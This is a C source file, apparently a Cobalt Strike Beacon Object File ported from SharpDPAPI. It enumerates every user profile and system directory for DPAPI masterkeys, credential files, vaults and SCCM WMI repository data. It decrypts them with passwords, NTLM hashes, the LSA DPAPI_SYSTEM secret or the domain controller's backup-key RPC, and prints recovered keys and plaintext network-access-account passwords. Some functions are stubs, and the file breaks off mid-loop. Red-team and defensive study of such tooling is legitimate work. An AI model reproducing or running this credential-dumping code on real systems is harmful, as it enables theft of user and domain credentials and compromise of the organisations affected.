/*
 * triage.c — File system triage operations for DPAPI artifacts
 * Ported from SharpDPAPI/lib/Triage.cs
 *
 * Handles enumerating and triaging masterkeys, credentials,
 * vaults, certificates, and application-specific DPAPI data.
 */
#include "triage.h"
#include "lsadump.h"
#include "bkrp.h"
#include "beacon.h"

/* ---- Internal: read file into buffer ---- */

/* read_file_bytes_ex — read an entire file into a freshly allocated buffer
 * Args: path = file to read, share_mode = FILE_SHARE_* flags for CreateFileW,
 *       out_data = receives buffer (caller frees with intFree), out_len = receives size */
static BOOL read_file_bytes_ex(const wchar_t* path, DWORD share_mode,
                               BYTE** out_data, int* out_len) {
    HANDLE hFile;
    DWORD size, read;

#ifdef BOF
    hFile = KERNEL32$CreateFileW(path, GENERIC_READ, share_mode, NULL,
                                  OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    size = KERNEL32$GetFileSize(hFile, NULL);
    if (size == INVALID_FILE_SIZE || size == 0) {
        KERNEL32$CloseHandle(hFile);
        return FALSE;
    }

    *out_data = (BYTE*)intAlloc(size);
    if (!*out_data) { KERNEL32$CloseHandle(hFile); return FALSE; }

    if (!KERNEL32$ReadFile(hFile, *out_data, size, &read, NULL) || read != size) {
        intFree(*out_data);
        *out_data = NULL;
        KERNEL32$CloseHandle(hFile);
        return FALSE;
    }

    KERNEL32$CloseHandle(hFile);
#else
    hFile = CreateFileW(path, GENERIC_READ, share_mode, NULL,
                         OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    size = GetFileSize(hFile, NULL);
    if (size == INVALID_FILE_SIZE || size == 0) { CloseHandle(hFile); return FALSE; }

    *out_data = (BYTE*)intAlloc(size);
    if (!*out_data) { CloseHandle(hFile); return FALSE; }

    if (!ReadFile(hFile, *out_data, size, &read, NULL) || read != size) {
        intFree(*out_data);
        *out_data = NULL;
        CloseHandle(hFile);
        return FALSE;
    }

    CloseHandle(hFile);
#endif

    *out_len = (int)size;
    return TRUE;
}

/* read_file_bytes — read a file opened with read-only sharing
 * Args: path = file to read, out_data = receives buffer, out_len = receives size */
static BOOL read_file_bytes(const wchar_t* path, BYTE** out_data, int* out_len) {
    return read_file_bytes_ex(path, FILE_SHARE_READ, out_data, out_len);
}

/* ---- Internal: enumerate files in a directory ---- */
typedef void (*FILE_CALLBACK)(const wchar_t* full_path, void* ctx);

static void enumerate_files(const wchar_t* dir, const wchar_t* pattern,
                            FILE_CALLBACK callback, void* ctx) {
    wchar_t search[MAX_PATH * 2];
    _snwprintf(search, MAX_PATH * 2 - 1, L"%s\\%s", dir, pattern ? pattern : L"*");
    search[MAX_PATH * 2 - 1] = L'\0';

    WIN32_FIND_DATAW ffd;
    HANDLE hFind;

#ifdef BOF
    hFind = KERNEL32$FindFirstFileW(search, &ffd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (wcscmp(ffd.cFileName, L".") == 0 || wcscmp(ffd.cFileName, L"..") == 0) continue;

        wchar_t full_path[MAX_PATH * 2];
        _snwprintf(full_path, MAX_PATH * 2 - 1, L"%s\\%s", dir, ffd.cFileName);
        full_path[MAX_PATH * 2 - 1] = L'\0';
        if (callback) callback(full_path, ctx);
    } while (KERNEL32$FindNextFileW(hFind, &ffd));
    KERNEL32$FindClose(hFind);
#else
    hFind = FindFirstFileW(search, &ffd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (wcscmp(ffd.cFileName, L".") == 0 || wcscmp(ffd.cFileName, L"..") == 0) continue;

        wchar_t full_path[MAX_PATH * 2];
        _snwprintf(full_path, MAX_PATH * 2 - 1, L"%s\\%s", dir, ffd.cFileName);
        full_path[MAX_PATH * 2 - 1] = L'\0';
        if (callback) callback(full_path, ctx);
    } while (FindNextFileW(hFind, &ffd));
    FindClose(hFind);
#endif
}

/* ---- Internal: enumerate subdirectories ---- */
static void enumerate_dirs(const wchar_t* dir, FILE_CALLBACK callback, void* ctx) {
    wchar_t search[MAX_PATH * 2];
    _snwprintf(search, MAX_PATH * 2 - 1, L"%s\\*", dir);
    search[MAX_PATH * 2 - 1] = L'\0';

    WIN32_FIND_DATAW ffd;
    HANDLE hFind;

#ifdef BOF
    hFind = KERNEL32$FindFirstFileW(search, &ffd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (!(ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (wcscmp(ffd.cFileName, L".") == 0 || wcscmp(ffd.cFileName, L"..") == 0) continue;

        wchar_t full_path[MAX_PATH * 2];
        _snwprintf(full_path, MAX_PATH * 2 - 1, L"%s\\%s", dir, ffd.cFileName);
        full_path[MAX_PATH * 2 - 1] = L'\0';
        if (callback) callback(full_path, ctx);
    } while (KERNEL32$FindNextFileW(hFind, &ffd));
    KERNEL32$FindClose(hFind);
#else
    hFind = FindFirstFileW(search, &ffd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (!(ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (wcscmp(ffd.cFileName, L".") == 0 || wcscmp(ffd.cFileName, L"..") == 0) continue;

        wchar_t full_path[MAX_PATH * 2];
        _snwprintf(full_path, MAX_PATH * 2 - 1, L"%s\\%s", dir, ffd.cFileName);
        full_path[MAX_PATH * 2 - 1] = L'\0';
        if (callback) callback(full_path, ctx);
    } while (FindNextFileW(hFind, &ffd));
    FindClose(hFind);
#endif
}

/* ============================================================
 * Masterkey Triage Context
 * ============================================================ */

typedef struct {
    MASTERKEY_CACHE* cache;
    const BYTE* pvk;
    int pvk_len;
    const char* password;
    const char* ntlm;
    const char* credkey;
    BOOL use_rpc;
    const wchar_t* dc_name;  /* DC for RPC calls */
    const char* sid;
    BOOL hashes_only;
    int processed;
    int decrypted;
} MK_TRIAGE_CTX;

/* ---- Callback: process a single masterkey file ---- */
static void triage_masterkey_file_cb(const wchar_t* path, void* ctx) {
    MK_TRIAGE_CTX* tc = (MK_TRIAGE_CTX*)ctx;
    BYTE* data = NULL;
    int data_len = 0;

    if (!read_file_bytes(path, &data, &data_len)) return;
    tc->processed++;

    /* Parse the masterkey file */
    BYTE* mk_bytes = NULL;
    BYTE* bk_bytes = NULL;
    BYTE* dk_bytes = NULL;
    int mk_len = 0, bk_len = 0, dk_len = 0;
    GUID mk_guid = { 0 };

    if (!parse_masterkey_file(data, data_len, &mk_bytes, &mk_len,
                              &bk_bytes, &bk_len, &dk_bytes, &dk_len, &mk_guid)) {
        intFree(data);
        return;
    }

    if (tc->hashes_only && mk_bytes) {
        /* Output hash format only */
        char* sid = tc->sid ? (char*)tc->sid : extract_sid_from_path(path);
        if (sid && mk_bytes) {
            char* hash = format_hash(mk_bytes, mk_len, sid);
            if (hash) {
                BeaconPrintf(CALLBACK_OUTPUT, "%s\n", hash);
                intFree(hash);
            }
        }
        if (sid != tc->sid && sid) intFree(sid);
    }

    /* Try to decrypt with each available key */
    BYTE sha1[20];
    BOOL decrypted = FALSE;

    /* Try PVK (domain backup key) first */
    if (!decrypted && tc->pvk && tc->pvk_len > 0 && dk_bytes && dk_len > 0) {
        /* Use domain key from the masterkey file with PVK */
        /* This involves RSA decryption of the domain key section */
        /* Simplified: try the domain key path */
        if (decrypt_masterkey_with_sha(mk_bytes, mk_len, tc->pvk, tc->pvk_len, sha1)) {
            decrypted = TRUE;
        }
    }

    /* Try password */
    if (!decrypted && tc->password) {
        char* sid = tc->sid ? (char*)tc->sid : extract_sid_from_path(path);
        if (sid) {
            BYTE* pre_key = NULL;
            int pk_len = 0;
            if (derive_pre_key(tc->password, sid, FALSE, 1, &pre_key, &pk_len)) {
                if (decrypt_masterkey(mk_bytes, mk_len, pre_key, pk_len, sha1))
                    decrypted = TRUE;
                intFree(pre_key);
            }
            /* Also try NTLM-based pre-key */
            if (!decrypted) {
                if (derive_pre_key(tc->password, sid, FALSE, 2, &pre_key, &pk_len)) {
                    if (decrypt_masterkey(mk_bytes, mk_len, pre_key, pk_len, sha1))
                        decrypted = TRUE;
                    intFree(pre_key);
                }
            }
            if (sid != tc->sid) intFree(sid);
        }
    }

    /* Try NTLM hash directly */
    if (!decrypted && tc->ntlm) {
        int ntlm_len = 0;
        BYTE* ntlm_bytes = hex_to_bytes(tc->ntlm, &ntlm_len);
        if (ntlm_bytes && ntlm_len == 16) {
            char* sid = tc->sid ? (char*)tc->sid : extract_sid_from_path(path);
            if (sid) {
                BYTE pre_key[20];
                if (hmac_sha1(ntlm_bytes, 16, (BYTE*)sid, strlen(sid), pre_key)) {
                    if (decrypt_masterkey(mk_bytes, mk_len, pre_key, 20, sha1))
                        decrypted = TRUE;
                }
                if (sid != tc->sid) intFree(sid);
            }
            intFree(ntlm_bytes);
        }
    }

    /* Try RPC (MS-BKRP) — ask the DC to decrypt the domain key */
    if (!decrypted && tc->use_rpc && tc->dc_name) {
        BYTE* dk = NULL;
        int dkl = 0;
        if (dpapi_get_domain_key(data, data_len, &dk, &dkl)) {
            BYTE rpc_key[64];
            int rpc_len = 0;
            if (bkrp_decrypt_masterkey(tc->dc_name, dk, dkl, rpc_key, &rpc_len)) {
                /* Hash the 64-byte plaintext key to get the SHA1 */
                sha1_hash(rpc_key, rpc_len, sha1);
                decrypted = TRUE;
            }
            intFree(dk);
        }
    }

    if (decrypted) {
        /* Add to cache */
        mk_cache_add(tc->cache, &mk_guid, sha1);
        tc->decrypted++;

        char* guid_str = guid_to_string(&mk_guid);
        char* sha1_hex = bytes_to_hex(sha1, 20);
        if (guid_str && sha1_hex) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] %s : %s\n", guid_str, sha1_hex);
        }
        if (guid_str) intFree(guid_str);
        if (sha1_hex) intFree(sha1_hex);
    }

    if (mk_bytes) intFree(mk_bytes);
    if (bk_bytes) intFree(bk_bytes);
    if (dk_bytes) intFree(dk_bytes);
    intFree(data);
}

/* ============================================================
 * Main Triage Functions
 * ============================================================ */

BOOL triage_user_masterkeys(MASTERKEY_CACHE* cache,
                            const BYTE* pvk, int pvk_len,
                            const char* password,
                            const char* ntlm,
                            const char* credkey,
                            BOOL use_rpc,
                            const wchar_t* target,
                            const wchar_t* server,
                            BOOL hashes_only,
                            const char* sid) {
    MK_TRIAGE_CTX ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.cache = cache;
    ctx.pvk = pvk;
    ctx.pvk_len = pvk_len;
    ctx.password = password;
    ctx.ntlm = ntlm;
    ctx.credkey = credkey;
    ctx.use_rpc = use_rpc;
    ctx.hashes_only = hashes_only;
    ctx.sid = sid;
    ctx.dc_name = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging user masterkeys...\n");

    /* If RPC mode, discover the DC */
    wchar_t* dc_alloc = NULL;
    if (use_rpc) {
        PDOMAIN_CONTROLLER_INFOW dci = NULL;
        DWORD rc;
#ifdef BOF
        rc = NETAPI32$DsGetDcNameW(NULL, NULL, NULL, NULL, 0, &dci);
#else
        rc = DsGetDcNameW(NULL, NULL, NULL, NULL, 0, &dci);
#endif
        if (rc == 0 && dci && dci->DomainControllerName) {
            /* DomainControllerName is like "\\DC01" — skip leading backslashes */
            wchar_t* name = dci->DomainControllerName;
            while (*name == L'\\') name++;
            int len = wcslen(name);
            dc_alloc = (wchar_t*)intAlloc((len + 1) * sizeof(wchar_t));
            if (dc_alloc) {
                memcpy(dc_alloc, name, len * sizeof(wchar_t));
                dc_alloc[len] = 0;
                ctx.dc_name = dc_alloc;
            }
#ifdef BOF
            NETAPI32$NetApiBufferFree(dci);
#else
            NetApiBufferFree(dci);
#endif
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Using DC: %S for RPC masterkey decryption\n", ctx.dc_name);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[!] Failed to discover DC (err 0x%08X). /rpc requires domain membership.\n", rc);
        }
    }

    /* If a target file/folder is specified, triage it directly instead of
     * enumerating user profiles (lets SYSTEM copy files out, then run the
     * RPC under an impersonated user token) */
    if (target) {
        DWORD attrs;
#ifdef BOF
        attrs = KERNEL32$GetFileAttributesW(target);
#else
        attrs = GetFileAttributesW(target);
#endif
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            BeaconPrintf(CALLBACK_ERROR, "[!] Target path not found or not accessible\n");
            if (dc_alloc) intFree(dc_alloc);
            return FALSE;
        }
        if (attrs & FILE_ATTRIBUTE_DIRECTORY)
            enumerate_files(target, NULL, triage_masterkey_file_cb, &ctx);
        else
            triage_masterkey_file_cb(target, &ctx);

        if (dc_alloc) intFree(dc_alloc);
        BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Processed %d masterkey files, decrypted %d\n",
                     ctx.processed, ctx.decrypted);
        return (ctx.decrypted > 0);
    }

    /* Get all user profile directories */
    int user_count = 0;
    wchar_t** users = get_user_folders(&user_count);

    for (int i = 0; i < user_count; i++) {
        wchar_t mk_path[MAX_PATH * 2];
        _snwprintf(mk_path, MAX_PATH * 2 - 1, L"%s\\AppData\\Roaming\\Microsoft\\Protect", users[i]);
        mk_path[MAX_PATH * 2 - 1] = L'\0';

        /* For each SID directory, triage masterkey files */
        WIN32_FIND_DATAW ffd;
        wchar_t search[MAX_PATH * 2];
        _snwprintf(search, MAX_PATH * 2 - 1, L"%s\\S-1-5-*", mk_path);
        search[MAX_PATH * 2 - 1] = L'\0';

        HANDLE hFind;
#ifdef BOF
        hFind = KERNEL32$FindFirstFileW(search, &ffd);
#else
        hFind = FindFirstFileW(search, &ffd);
#endif
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (!(ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;

                wchar_t sid_path[MAX_PATH * 2];
                _snwprintf(sid_path, MAX_PATH * 2 - 1, L"%s\\%s", mk_path, ffd.cFileName);
                sid_path[MAX_PATH * 2 - 1] = L'\0';

                /* Extract SID from directory name */
                char* user_sid = wide_to_utf8(ffd.cFileName);
                ctx.sid = user_sid;

                char* user_folder = wide_to_utf8(users[i]);
                BeaconPrintf(CALLBACK_OUTPUT, "\n[*] User: %s (%s)\n",
                             user_sid ? user_sid : "?",
                             user_folder ? user_folder : "?");
                if (user_folder) intFree(user_folder);

                enumerate_files(sid_path, NULL, triage_masterkey_file_cb, &ctx);

                if (user_sid) intFree(user_sid);

#ifdef BOF
            } while (KERNEL32$FindNextFileW(hFind, &ffd));
            KERNEL32$FindClose(hFind);
#else
            } while (FindNextFileW(hFind, &ffd));
            FindClose(hFind);
#endif
        }
    }

    /* Free user folders */
    for (int i = 0; i < user_count; i++) {
        intFree(users[i]);
    }
    if (users) intFree(users);
    if (dc_alloc) intFree(dc_alloc);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Processed %d masterkey files, decrypted %d\n",
                 ctx.processed, ctx.decrypted);

    return (ctx.decrypted > 0);
}

/* ---- System masterkey triage ---- */
BOOL triage_system_masterkeys(MASTERKEY_CACHE* cache) {
    /*
     * System masterkeys are at:
     *   C:\Windows\System32\Microsoft\Protect\S-1-5-18\
     * Key is DPAPI_SYSTEM LSA secret
     */
    BYTE* dpapi_key = NULL;
    int key_len = 0;

    if (!is_high_integrity()) {
        BeaconPrintf(CALLBACK_ERROR, "[!] System masterkey triage requires high integrity\n");
        return FALSE;
    }

    if (!get_dpapi_keys(&dpapi_key, &key_len)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to retrieve DPAPI_SYSTEM key\n");
        return FALSE;
    }

    /* DPAPI_SYSTEM: [4 version][20 machine key][20 user key] */
    BYTE* machine_key = dpapi_key + 4;   /* 20 bytes */
    BYTE* user_key = dpapi_key + 24;      /* 20 bytes */

    char* mk_hex = bytes_to_hex(machine_key, 20);
    char* uk_hex = bytes_to_hex(user_key, 20);
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] DPAPI_SYSTEM machine key: %s\n", mk_hex ? mk_hex : "?");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] DPAPI_SYSTEM user key:    %s\n", uk_hex ? uk_hex : "?");
    if (mk_hex) intFree(mk_hex);
    if (uk_hex) intFree(uk_hex);

    /* Triage system masterkeys */
    wchar_t system_path[] = L"C:\\Windows\\System32\\Microsoft\\Protect\\S-1-5-18";

    MK_TRIAGE_CTX ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.cache = cache;
    /* For system masterkeys, the key is the HMAC-SHA1 of DPAPI_SYSTEM key */
    ctx.pvk = dpapi_key;
    ctx.pvk_len = key_len;

    enumerate_files(system_path, NULL, triage_masterkey_file_cb, &ctx);

    intFree(dpapi_key);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] System masterkeys: processed %d, decrypted %d\n",
                 ctx.processed, ctx.decrypted);

    return (ctx.decrypted > 0);
}

/* ============================================================
 * Credential Triage
 * ============================================================ */

typedef struct {
    MASTERKEY_CACHE* cache;
    int found;
    BOOL unprotect;
} CRED_TRIAGE_CTX;

static void triage_cred_file_cb(const wchar_t* path, void* ctx) {
    CRED_TRIAGE_CTX* tc = (CRED_TRIAGE_CTX*)ctx;
    BYTE* data = NULL;
    int data_len = 0;

    if (!read_file_bytes(path, &data, &data_len)) return;

    char* path_str = wide_to_utf8(path);
    BeaconPrintf(CALLBACK_OUTPUT, "\n  CredFile     : %s\n", path_str ? path_str : "?");
    if (path_str) intFree(path_str);

    describe_credential(data, data_len, tc->cache, tc->unprotect);
    tc->found++;

    intFree(data);
}

BOOL triage_cred_file(MASTERKEY_CACHE* cache, const wchar_t* file_path, BOOL unprotect) {
    CRED_TRIAGE_CTX ctx = { cache, 0, unprotect };
    triage_cred_file_cb(file_path, &ctx);
    return (ctx.found > 0);
}

BOOL triage_cred_folder(MASTERKEY_CACHE* cache, const wchar_t* folder, BOOL unprotect) {
    CRED_TRIAGE_CTX ctx = { cache, 0, unprotect };
    enumerate_files(folder, NULL, triage_cred_file_cb, &ctx);
    return (ctx.found > 0);
}

BOOL triage_user_creds(MASTERKEY_CACHE* cache,
                       const wchar_t* target,
                       const wchar_t* server,
                       BOOL unprotect) {
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging user credentials...\n");

    int user_count = 0;
    wchar_t** users = get_user_folders(&user_count);

    for (int i = 0; i < user_count; i++) {
        wchar_t cred_path[MAX_PATH * 2];
        _snwprintf(cred_path, MAX_PATH * 2 - 1, L"%s\\AppData\\Roaming\\Microsoft\\Credentials", users[i]);
        cred_path[MAX_PATH * 2 - 1] = L'\0';
        triage_cred_folder(cache, cred_path, unprotect);

        /* Also check Local\Credentials */
        _snwprintf(cred_path, MAX_PATH * 2 - 1, L"%s\\AppData\\Local\\Microsoft\\Credentials", users[i]);
        cred_path[MAX_PATH * 2 - 1] = L'\0';
        triage_cred_folder(cache, cred_path, unprotect);
    }

    for (int i = 0; i < user_count; i++) intFree(users[i]);
    if (users) intFree(users);

    return TRUE;
}

BOOL triage_system_creds(MASTERKEY_CACHE* cache, BOOL unprotect) {
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging system credentials...\n");

    wchar_t path[] = L"C:\\Windows\\System32\\config\\systemprofile\\AppData\\Local\\Microsoft\\Credentials";
    return triage_cred_folder(cache, path, unprotect);
}

/* ============================================================
 * Vault Triage
 * ============================================================ */

BOOL triage_vault_folder(MASTERKEY_CACHE* cache, const wchar_t* folder) {
    /* Read Policy.vpol first, then credential files */
    wchar_t vpol_path[MAX_PATH * 2];
    _snwprintf(vpol_path, MAX_PATH * 2 - 1, L"%s\\Policy.vpol", folder);
    vpol_path[MAX_PATH * 2 - 1] = L'\0';

    BYTE* vpol_data = NULL;
    int vpol_len = 0;
    BYTE* aes128 = NULL;
    BYTE* aes256 = NULL;

    if (read_file_bytes(vpol_path, &vpol_data, &vpol_len)) {
        describe_vault_policy(vpol_data, vpol_len, cache, &aes128, &aes256, NULL);
        intFree(vpol_data);
    }

    /* Enumerate .vcrd files */
    WIN32_FIND_DATAW ffd;
    wchar_t search[MAX_PATH * 2];
    _snwprintf(search, MAX_PATH * 2 - 1, L"%s\\*.vcrd", folder);
    search[MAX_PATH * 2 - 1] = L'\0';

    HANDLE hFind;
#ifdef BOF
    hFind = KERNEL32$FindFirstFileW(search, &ffd);
#else
    hFind = FindFirstFileW(search, &ffd);
#endif
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            wchar_t vcrd_path[MAX_PATH * 2];
            _snwprintf(vcrd_path, MAX_PATH * 2 - 1, L"%s\\%s", folder, ffd.cFileName);
            vcrd_path[MAX_PATH * 2 - 1] = L'\0';

            BYTE* data = NULL;
            int data_len = 0;
            if (read_file_bytes(vcrd_path, &data, &data_len)) {
                describe_vault_cred(data, data_len, aes128, aes256, NULL);
                intFree(data);
            }
#ifdef BOF
        } while (KERNEL32$FindNextFileW(hFind, &ffd));
        KERNEL32$FindClose(hFind);
#else
        } while (FindNextFileW(hFind, &ffd));
        FindClose(hFind);
#endif
    }

    if (aes128) intFree(aes128);
    if (aes256) intFree(aes256);

    return TRUE;
}

/* triage_vault_folder_cb — adapter between enumerate_dirs and triage_vault_folder
 * Args: full_path = vault subdirectory path, ctx = MASTERKEY_CACHE* */
static void triage_vault_folder_cb(const wchar_t* full_path, void* ctx) {
    triage_vault_folder((MASTERKEY_CACHE*)ctx, full_path);
}

BOOL triage_user_vaults(MASTERKEY_CACHE* cache,
                        const wchar_t* target,
                        const wchar_t* server) {
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging user vaults...\n");

    int user_count = 0;
    wchar_t** users = get_user_folders(&user_count);

    for (int i = 0; i < user_count; i++) {
        wchar_t vault_path[MAX_PATH * 2];
        _snwprintf(vault_path, MAX_PATH * 2 - 1, L"%s\\AppData\\Roaming\\Microsoft\\Vault", users[i]);
        vault_path[MAX_PATH * 2 - 1] = L'\0';

        /* Each vault is in a {GUID} subdirectory */
        enumerate_dirs(vault_path, triage_vault_folder_cb, cache);

        _snwprintf(vault_path, MAX_PATH * 2 - 1, L"%s\\AppData\\Local\\Microsoft\\Vault", users[i]);
        vault_path[MAX_PATH * 2 - 1] = L'\0';
        enumerate_dirs(vault_path, triage_vault_folder_cb, cache);
    }

    for (int i = 0; i < user_count; i++) intFree(users[i]);
    if (users) intFree(users);

    return TRUE;
}

BOOL triage_system_vaults(MASTERKEY_CACHE* cache) {
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging system vaults...\n");

    wchar_t path[] = L"C:\\Windows\\System32\\config\\systemprofile\\AppData\\Local\\Microsoft\\Vault";
    enumerate_dirs(path, triage_vault_folder_cb, cache);
    return TRUE;
}

/* ============================================================
 * Certificate / KeePass / RDCMan / PS stubs (Phase 3)
 * ============================================================ */

BOOL triage_user_certs(MASTERKEY_CACHE* cache, const wchar_t* target,
                       const wchar_t* server, BOOL show_all) {
    /* TODO: Phase 3 */
    return FALSE;
}

BOOL triage_system_certs(MASTERKEY_CACHE* cache, const wchar_t* target,
                         BOOL show_all) {
    /* TODO: Phase 3 */
    return FALSE;
}

BOOL triage_cert_folder(MASTERKEY_CACHE* cache, const wchar_t* folder,
                        BOOL show_all) {
    return FALSE;
}

BOOL triage_cert_file(MASTERKEY_CACHE* cache, const wchar_t* file_path,
                      BOOL show_all) {
    return FALSE;
}

BOOL triage_keepass(MASTERKEY_CACHE* cache, const wchar_t* target,
                    BOOL unprotect) {
    return FALSE;
}

BOOL triage_keepass_key_file(MASTERKEY_CACHE* cache, const wchar_t* file_path,
                             BOOL unprotect) {
    return FALSE;
}

BOOL triage_rdcman(MASTERKEY_CACHE* cache, const wchar_t* target,
                   BOOL unprotect) {
    return FALSE;
}

BOOL triage_rdcman_file(MASTERKEY_CACHE* cache, const wchar_t* file_path,
                        BOOL unprotect) {
    return FALSE;
}

BOOL triage_rdg_folder(MASTERKEY_CACHE* cache, const wchar_t* folder,
                       BOOL unprotect) {
    return FALSE;
}

BOOL triage_rdg_file(MASTERKEY_CACHE* cache, const wchar_t* file_path,
                     BOOL unprotect) {
    return FALSE;
}

BOOL triage_ps_cred_file(MASTERKEY_CACHE* cache, const wchar_t* file_path,
                         BOOL unprotect) {
    return FALSE;
}

BOOL display_cred_profile(const wchar_t* file_path, const char* username,
                          const char* password_enc) {
    return FALSE;
}

/* ============================================================
 * Chrome / Search / SCCM stubs (Phase 5)
 * ============================================================ */

BOOL triage_chrome_logins(MASTERKEY_CACHE* cache,
                          const wchar_t* target, const wchar_t* server,
                          BOOL unprotect,
                          const BYTE* state_key, int state_key_len) {
    /* TODO: Phase 5 — parse Chrome Login Data SQLite */
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Chrome logins triage (not yet implemented)\n");
    return FALSE;
}

BOOL triage_chrome_cookies(MASTERKEY_CACHE* cache,
                           const wchar_t* target, const wchar_t* server,
                           BOOL unprotect,
                           const BYTE* state_key, int state_key_len,
                           const char* cookie_regex, const char* url_regex) {
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Chrome cookies triage (not yet implemented)\n");
    return FALSE;
}

BOOL triage_chrome_statekeys(MASTERKEY_CACHE* cache,
                             const wchar_t* target, const wchar_t* server,
                             BOOL unprotect) {
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Chrome state keys triage (not yet implemented)\n");
    return FALSE;
}

BOOL triage_search(MASTERKEY_CACHE* cache,
                   const wchar_t* target, const wchar_t* server,
                   const char* pattern) {
    BeaconPrintf(CALLBACK_OUTPUT, "[*] DPAPI blob search (not yet implemented)\n");
    return FALSE;
}

/* sccm_ci_find — case-insensitive search for an ASCII pattern in a byte buffer
 * Args: haystack/haystack_len = buffer to scan, needle/needle_len = ASCII pattern
 * Returns offset of the first match, or -1 */
static int sccm_ci_find(const BYTE* haystack, int haystack_len,
                        const char* needle, int needle_len) {
    if (!haystack || !needle || needle_len <= 0 || haystack_len < needle_len) return -1;

    int first = tolower((BYTE)needle[0]);
    for (int i = 0; i <= haystack_len - needle_len; i++) {
        if (tolower(haystack[i]) != first) continue;
        int j = 1;
        for (; j < needle_len; j++) {
            if (tolower(haystack[i + j]) != tolower((BYTE)needle[j])) break;
        }
        if (j == needle_len) return i;
    }
    return -1;
}

/* sccm_decrypt_naa_blob — hex-decode a PolicySecret blob, strip its 4-byte length
 * prefix and decrypt it as a DPAPI blob (SharpDPAPI NAADecrypt)
 * Args: hex = null-terminated hex string from the CDATA section,
 *       label = display label, cache = decrypted machine masterkeys */
static void sccm_decrypt_naa_blob(const char* hex, const char* label,
                                  MASTERKEY_CACHE* cache) {
    int blob_len = 0;
    BYTE* blob = hex_to_bytes(hex, &blob_len);
    if (!blob || blob_len <= 4) {
        BeaconPrintf(CALLBACK_ERROR, "    [!] Invalid %s blob\n", label);
        if (blob) intFree(blob);
        return;
    }

    char* dec = NULL;
    int dec_len = 0;
    describe_dpapi_blob(blob + 4, blob_len - 4, cache, FALSE, &dec, &dec_len);
    intFree(blob);

    if (!dec || dec_len <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "    [!] %s decryption failed\n", label);
        return;
    }

    /* Unicode heuristic: mostly-zero odd bytes means UTF-16LE */
    int odd = 0, zeros = 0;
    for (int i = 1; i < dec_len; i += 2) {
        odd++;
        if (((BYTE*)dec)[i] == 0) zeros++;
    }

    if (odd > 0 && zeros * 2 >= odd) {
        /* SharpDPAPI trims the decoded string at the last NUL byte */
        int use_len = dec_len;
        for (int i = dec_len - 1; i > 1; i--) {
            if (((BYTE*)dec)[i] == 0) { use_len = i; break; }
        }
        use_len &= ~1;

        char* utf8 = wide_to_utf8_n((wchar_t*)dec, use_len / 2);
        BeaconPrintf(CALLBACK_OUTPUT, "    %s : %s\n", label, utf8 ? utf8 : "?");
        if (utf8) intFree(utf8);
    } else {
        char* hex_out = bytes_to_hex((BYTE*)dec, dec_len);
        BeaconPrintf(CALLBACK_OUTPUT, "    %s : %s\n", label, hex_out ? hex_out : "?");
        if (hex_out) intFree(hex_out);
    }

    intFree(dec);
}

BOOL triage_sccm(MASTERKEY_CACHE* cache, const wchar_t* target) {
    /* SharpDPAPI ParseFile: extract NAA PolicySecret blobs from the WMI
     * repository OBJECTS.DATA file and decrypt them with machine masterkeys */
    static const char NAA_MARKER[] = "CCM_NetworkAccessAccount";
    static const char PS_PREFIX[] = "<PolicySecret Version=\"1\"><![CDATA[";
    static const char PS_SUFFIX[] = "]]></PolicySecret>";
    static const wchar_t DEFAULT_OBJECTS[] = L"C:\\Windows\\System32\\wbem\\Repository\\OBJECTS.DATA";
    static const char* LABELS[2] = { "Plaintext NAA Username", "Plaintext NAA Password" };

    const wchar_t* path = (target && target[0]) ? target : DEFAULT_OBJECTS;

    char* path_str = wide_to_utf8(path);
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging SCCM OBJECTS.DATA file: %s\n",
                 path_str ? path_str : "?");
    if (path_str) intFree(path_str);

    /* Winmgmt holds OBJECTS.DATA open — request write sharing like SharpDPAPI */
    BYTE* data = NULL;
    int data_len = 0;
    if (!read_file_bytes_ex(path, FILE_SHARE_READ | FILE_SHARE_WRITE, &data, &data_len)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to read OBJECTS.DATA file\n");
        return FALSE;
    }

    int pos = 0;
    int accounts = 0;

    while (pos < data_len) {
        int rel = sccm_ci_find(data + pos, data_len - pos,
                               NAA_MARKER, sizeof(NAA_MARKER) - 1);
        if (rel < 0) break;
        pos += rel + (sizeof(NAA_MARKER) - 1);

        accounts++;
        BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Triaging SCCM Network Access Account Credentials\n");

        /* Each NAA record holds two PolicySecret blobs: username then password */
        for (int b = 0; b < 2; b++) {
